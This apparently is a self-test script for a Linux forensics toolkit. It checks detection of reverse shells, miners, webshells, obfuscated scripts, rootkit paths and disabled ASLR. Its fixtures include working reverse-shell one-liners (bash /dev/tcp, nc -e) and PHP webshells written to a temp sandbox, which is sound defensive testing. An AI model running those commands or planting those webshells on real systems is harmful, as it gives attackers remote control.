#!/usr/bin/env bash
# =============================================================================
# selftest_detections.sh - Detection Regression Test
# Linux DFIR Toolkit
#
# Proves the detection LOGIC actually fires (syntax-passing != works). Drops
# known-bad fixtures in a temp sandbox and asserts each detection function
# flags them, and that benign inputs do NOT trip them (false-positive guard).
#
# Run after any change to lib_detect.sh or signatures.conf:
#   bash Tools/selftest_detections.sh
#
# Exit 0 = all tests pass; 1 = one or more failed.
# =============================================================================

set -u
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
TOOLKIT_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
export DFIR_SCRIPT_DIR="$TOOLKIT_ROOT"
. "${TOOLKIT_ROOT}/Tools/lib_common.sh"
. "${TOOLKIT_ROOT}/Tools/lib_detect.sh"

_PASS=0
_FAIL=0

# assert_true  <description> <command...>  -> expects command to SUCCEED (detect)
assert_true() {
    local desc="$1"; shift
    if "$@" >/dev/null 2>&1; then
        printf '  [PASS] %s\n' "$desc"; _PASS=$((_PASS + 1))
    else
        printf '  [FAIL] %s\n' "$desc"; _FAIL=$((_FAIL + 1))
    fi
}
# assert_false <description> <command...>  -> expects command to FAIL (no false positive)
assert_false() {
    local desc="$1"; shift
    if "$@" >/dev/null 2>&1; then
        printf '  [FAIL] %s (false positive)\n' "$desc"; _FAIL=$((_FAIL + 1))
    else
        printf '  [PASS] %s\n' "$desc"; _PASS=$((_PASS + 1))
    fi
}
# assert_eq <description> <expected> <actual>
assert_eq() {
    local desc="$1" exp="$2" act="$3"
    if [ "$exp" = "$act" ]; then
        printf '  [PASS] %s (=%s)\n' "$desc" "$act"; _PASS=$((_PASS + 1))
    else
        printf '  [FAIL] %s (expected %s, got %s)\n' "$desc" "$exp" "$act"; _FAIL=$((_FAIL + 1))
    fi
}

_SB="$(mktemp -d 2>/dev/null || echo /tmp/dfir_selftest_$$)"
mkdir -p "$_SB" 2>/dev/null
trap 'rm -rf "$_SB" 2>/dev/null' EXIT

printf '== Linux DFIR Toolkit -- detection self-test ==\n'

# ---- Reverse shell command lines ----
printf '\n[reverse shell cmdline]\n'
assert_true  "bash /dev/tcp"        is_reverse_shell_cmdline 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'
assert_true  "nc -e"                is_reverse_shell_cmdline 'nc -e /bin/sh 10.0.0.1 4444'
assert_true  "python socket"        is_reverse_shell_cmdline 'python -c "import socket,subprocess,os;s=socket.socket();s.connect((\"x\",1))"'
assert_false "benign bash"          is_reverse_shell_cmdline '/usr/bin/bash --login'

# ---- Crypto miner indicators ----
printf '\n[crypto miner]\n'
assert_true  "xmrig path"           is_miner_indicator '/tmp/xmrig'
assert_true  "kdevtmpfsi"           is_miner_indicator 'kdevtmpfsi'
assert_false "benign /usr/bin/ls"   is_miner_indicator '/usr/bin/ls'

# ---- Suspicious / tmp execution paths ----
printf '\n[tmp execution]\n'
assert_true  "/tmp exec"            is_tmp_execution '/tmp/.x/payload'
assert_true  "/dev/shm exec"        is_tmp_execution '/dev/shm/evil'
assert_false "benign /usr/sbin"     is_tmp_execution '/usr/sbin/sshd'

# ---- Webshell content ----
printf '\n[webshell content]\n'
printf '%s\n' '<?php system($_GET["cmd"]); ?>'            > "$_SB/shell.php"
printf '%s\n' '<?php eval(base64_decode($_POST["x"])); ?>' > "$_SB/shell2.php"
printf '%s\n' '<?php phpinfo(); ?>'                        > "$_SB/benign.php"
assert_true  "php system(\$_GET)"   check_webshell_patterns "$_SB/shell.php"
assert_true  "php eval(base64)"     check_webshell_patterns "$_SB/shell2.php"
assert_false "benign phpinfo"       check_webshell_patterns "$_SB/benign.php"

# ---- Entropy classification ----
printf '\n[entropy]\n'
# Low-entropy text script -> clean
printf '#!/bin/sh\necho hello world\nls -la /tmp\n' > "$_SB/clean.sh"
assert_eq "clean shell script" "clean" "$(classify_entropy "$_SB/clean.sh" script)"
# High-entropy random blob as a .sh -> script-obfuscated (>= 5.5)
head -c 4096 /dev/urandom 2>/dev/null | base64 > "$_SB/obf.sh" 2>/dev/null
_lbl=$(classify_entropy "$_SB/obf.sh" script)
assert_true "obfuscated script flagged ($_lbl)" sh -c "[ '$_lbl' = 'script-obfuscated' ]"

# ---- ELF detection ----
printf '\n[elf magic]\n'
printf '\177ELF\002\001\001' > "$_SB/fake.elf" 2>/dev/null
printf 'just text here\n'    > "$_SB/notelf.txt"
assert_true  "ELF magic detected" is_elf_file "$_SB/fake.elf"
assert_false "text not ELF"       is_elf_file "$_SB/notelf.txt"

# ---- Rootkit tripwire path matching ----
printf '\n[rootkit tripwire path]\n'
assert_true  "known tripwire path" is_rootkit_path '/usr/lib/.x'
assert_false "benign path"         is_rootkit_path '/usr/lib/libc.so.6'

# ---- Suspicious sysctl ----
printf '\n[sysctl]\n'
assert_true  "ASLR disabled"       check_suspicious_sysctl 'kernel.randomize_va_space' '0'
assert_false "ASLR enabled"        check_suspicious_sysctl 'kernel.randomize_va_space' '2'

# ---- Summary ----
printf '\n== RESULT: %d passed, %d failed ==\n' "$_PASS" "$_FAIL"
[ "$_FAIL" -eq 0 ] && exit 0 || exit 1
